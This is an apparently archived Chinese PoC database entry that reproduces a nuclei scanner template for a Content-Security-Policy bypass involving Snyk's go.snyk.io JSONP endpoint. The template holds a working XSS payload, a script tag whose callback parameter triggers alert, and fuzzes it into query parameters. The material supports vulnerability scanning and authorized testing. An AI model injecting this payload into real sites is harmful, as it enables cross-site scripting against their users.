---
title: 'snyk-go-csp-bypass: Content-Security-Policy Bypass - Snyk Go'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Snyk Go
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/snyk-go-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/T2GB11dFAu6uT6ptLnHMSIGvhseRU2NPK4ov5_XdBakQX0AsU98NliXddGuiKTsxapZ2fd-CiyiLf47YkxDbvGJKlo5HFismjlBM71HASak
references:
- https://s4e.io/tools/snyk-go-content-security-policy-bypass-scanner
- https://security.snyk.io/vuln/SNYK-DOTNET-ANGULARJS-10771086
- https://snyk.io/blog/how-can-a-content-security-policy-prevent-xss-and-other-vulnerabilities/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://security.snyk.io/package/npm/angular/1.5.1
- https://github.com/snyk/snyk-go-parser
---

# snyk-go-csp-bypass: Content-Security-Policy Bypass - Snyk Go

> 数据来源：[BiuPoC](https://poc.biu.life/ti/T2GB11dFAu6uT6ptLnHMSIGvhseRU2NPK4ov5_XdBakQX0AsU98NliXddGuiKTsxapZ2fd-CiyiLf47YkxDbvGJKlo5HFismjlBM71HASak) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Snyk Go
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: snyk-go-csp-bypass

info:
  name: Content-Security-Policy Bypass - Snyk Go
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,snyk-go,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "snyk.io"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: snyk_go_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://go.snyk.io/index.php/form/getForm?munchkinId=677-THP-415&form=1461&callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "snyk_go_csp_xss == true"
# digest: 4a0a00473045022100b9f05725589e09e93a3ad74fd9e58cea2e017ae3fa1217a4c9863337d86e2dce02201bae37cd026c41f325be4a9cb93a7985d2c147a57fe39b7c4830a6ff8fad980f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_snyk-go-csp-bypass-content-security-policy-bypass-snyk-go.yaml`](../../pocs/2025/2025_snyk-go-csp-bypass-content-security-policy-bypass-snyk-go.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/snyk-go-csp-bypass.yaml
- https://s4e.io/tools/snyk-go-content-security-policy-bypass-scanner
- https://security.snyk.io/vuln/SNYK-DOTNET-ANGULARJS-10771086
- https://snyk.io/blog/how-can-a-content-security-policy-prevent-xss-and-other-vulnerabilities/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://security.snyk.io/package/npm/angular/1.5.1
- https://github.com/snyk/snyk-go-parser
